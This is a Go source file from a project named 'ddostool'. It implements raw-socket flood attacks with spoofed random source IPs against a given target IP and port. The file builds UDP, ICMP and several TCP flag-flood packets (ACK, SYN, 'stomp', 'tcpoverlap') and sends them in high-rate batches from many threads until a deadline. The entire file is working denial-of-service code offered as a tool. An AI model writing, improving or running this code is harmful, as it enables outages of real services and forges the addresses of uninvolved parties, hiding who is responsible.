//go:build linux
// Cr. Vanterion
package raw

import (
	"context"
	"encoding/binary"
	"errors"
	"net"
	"runtime"
	"sync"
	"syscall"
	"time"

	"ddostool/internal/fastxdp"
	"ddostool/internal/preset"
	"ddostool/internal/stats"
)

func cksum(data []byte) uint16 {
	var sum uint32
	for i := 0; i+1 < len(data); i += 2 {
		sum += uint32(binary.BigEndian.Uint16(data[i : i+2]))
	}
	if len(data)%2 == 1 {
		sum += uint32(data[len(data)-1]) << 8
	}
	for sum>>16 != 0 {
		sum = (sum & 0xffff) + (sum >> 16)
	}
	return ^uint16(sum)
}

func randSrcIP(rng *fastxdp.Xorshift) [4]byte {
	return [4]byte{
		byte(rng.Intn(223) + 1), byte(rng.Intn(255)),
		byte(rng.Intn(255)), byte(rng.Intn(254) + 1),
	}
}

func buildIPv4(src, dst [4]byte, proto byte, payload []byte, rng *fastxdp.Xorshift) []byte {
	total := 20 + len(payload)
	ip := make([]byte, 20)
	ip[0] = 0x45
	binary.BigEndian.PutUint16(ip[2:4], uint16(total))
	binary.BigEndian.PutUint16(ip[4:6], uint16(rng.Intn(65535)))
	binary.BigEndian.PutUint16(ip[6:8], 0x4000)
	ip[8] = 64
	ip[9] = proto
	copy(ip[12:16], src[:])
	copy(ip[16:20], dst[:])
	ck := cksum(ip)
	binary.BigEndian.PutUint16(ip[10:12], ck)
	return append(ip, payload...)
}

func buildUDP(src, dst [4]byte, sp, dp uint16, payload []byte, rng *fastxdp.Xorshift) []byte {
	udp := make([]byte, 8)
	binary.BigEndian.PutUint16(udp[0:2], sp)
	binary.BigEndian.PutUint16(udp[2:4], dp)
	binary.BigEndian.PutUint16(udp[4:6], uint16(8+len(payload)))
	return buildIPv4(src, dst, 17, append(udp, payload...), rng)
}

func buildICMP(src, dst [4]byte, payload []byte, rng *fastxdp.Xorshift) []byte {
	icmp := make([]byte, 8)
	icmp[0] = 8
	binary.BigEndian.PutUint16(icmp[4:6], uint16(rng.Intn(65535)))
	binary.BigEndian.PutUint16(icmp[6:8], uint16(rng.Intn(65535)))
	seg := append(icmp, payload...)
	ck := cksum(seg)
	binary.BigEndian.PutUint16(seg[2:4], ck)
	return buildIPv4(src, dst, 1, seg, rng)
}

func buildTCP(src, dst [4]byte, sp, dp uint16, seq, ack uint32, flags byte,
	payload []byte, rng *fastxdp.Xorshift) []byte {
	h := make([]byte, 20)
	binary.BigEndian.PutUint16(h[0:2], sp)
	binary.BigEndian.PutUint16(h[2:4], dp)
	binary.BigEndian.PutUint32(h[4:8], seq)
	binary.BigEndian.PutUint32(h[8:12], ack)
	h[12] = 0x50
	h[13] = flags
	binary.BigEndian.PutUint16(h[14:16], 65535)
	seg := append(h, payload...)
	pseudo := make([]byte, 12)
	copy(pseudo[0:4], src[:])
	copy(pseudo[4:8], dst[:])
	pseudo[9] = 6
	binary.BigEndian.PutUint16(pseudo[10:12], uint16(len(seg)))
	ck := cksum(append(pseudo, seg...))
	binary.BigEndian.PutUint16(h[16:18], ck)
	return buildIPv4(src, dst, 6, append(h, payload...), rng)
}

func buildOne(mode string, src, dst [4]byte, port uint16,
	payloadSize int, rng *fastxdp.Xorshift) []byte {
	sp := uint16(rng.Intn(60000) + 1024)
	seq := rng.Uint32()
	ack := rng.Uint32()
	switch mode {
	case "udp":
		p := make([]byte, payloadSize)
		for i := range p {
			p[i] = byte(rng.Uint32())
		}
		return buildUDP(src, dst, sp, port, p, rng)
	case "icmp":
		p := make([]byte, 512)
		for i := range p {
			p[i] = byte(rng.Uint32())
		}
		return buildICMP(src, dst, p, rng)
	case "ack":
		return buildTCP(src, dst, sp, port, seq, ack, 0x10, nil, rng)
	case "stomp":
		p := make([]byte, 768)
		for i := range p {
			p[i] = byte(rng.Uint32())
		}
		return buildTCP(src, dst, sp, port, seq, ack, 0x18, p, rng)
	case "tcpsplit":
		return buildTCP(src, dst, sp, port, seq, ack, 0x02, nil, rng)
	case "tcpoverlap":
		p := make([]byte, 40)
		for i := range p {
			p[i] = byte(rng.Uint32())
		}
		return buildTCP(src, dst, sp, port, seq-10, ack, 0x10, p, rng)
	default:
		return buildTCP(src, dst, sp, port, seq, ack, 0x02, nil, rng)
	}
}

func RunAttack(ctx context.Context, mode, ip string, port, dur, threads int, st *stats.Job) error {
	dstIP := net.ParseIP(ip).To4()
	if dstIP == nil {
		return errors.New("bad ip")
	}
	var dst [4]byte
	copy(dst[:], dstIP)
	if threads <= 0 {
		threads = preset.Current.Threads
	}
	if threads > 256 {
		threads = 256
	}
	poolSize := preset.Current.PoolSize
	if poolSize <= 0 {
		poolSize = 32
	}
	payloadSize := preset.Current.PayloadSize
	if payloadSize <= 0 {
		payloadSize = 1200
	}
	pool := make([][]byte, poolSize)
	rng := fastxdp.NewXorshift(0xDEADBEEF)
	for i := 0; i < poolSize; i++ {
		pool[i] = buildOne(mode, randSrcIP(rng), dst, uint16(port), payloadSize, rng)
	}

	var deadline time.Time
	if dur > 0 {
		deadline = time.Now().Add(time.Duration(dur) * time.Second)
	}

	var wg sync.WaitGroup
	for t := 0; t < threads; t++ {
		wg.Add(1)
		go func(tid int) {
			defer wg.Done()
			runtime.LockOSThread()
			workerRaw(ctx, pool, dst, deadline, st, tid)
		}(t)
	}
	wg.Wait()
	return nil
}

func workerRaw(ctx context.Context, pool [][]byte, dst [4]byte,
	deadline time.Time, st *stats.Job, tid int) {
	fd, err := fastxdp.OpenRawIPv4()
	if err != nil {
		st.Errors.Add(1)
		return
	}
	defer syscall.Close(fd)
	bs := preset.Current.Batch
	if bs <= 0 || bs > fastxdp.MaxBatch {
		bs = 128
	}
	batch := fastxdp.NewMmsgBatch(fd, bs)
	rng := fastxdp.NewXorshift(uint64(tid+7) * 0x9e3779b9)
	n := len(pool)
	for {
		select {
		case <-ctx.Done():
			return
		default:
		}
		if !deadline.IsZero() && time.Now().After(deadline) {
			return
		}
		for i := 0; i < bs; i++ {
			batch.Add(pool[rng.Intn(n)], dst)
		}
		sent, err := batch.Flush()
		if err == nil {
			st.Sent.Add(int64(sent))
			st.Bytes.Add(int64(sent * len(pool[0])))
		} else {
			st.Errors.Add(1)
		}
	}
}
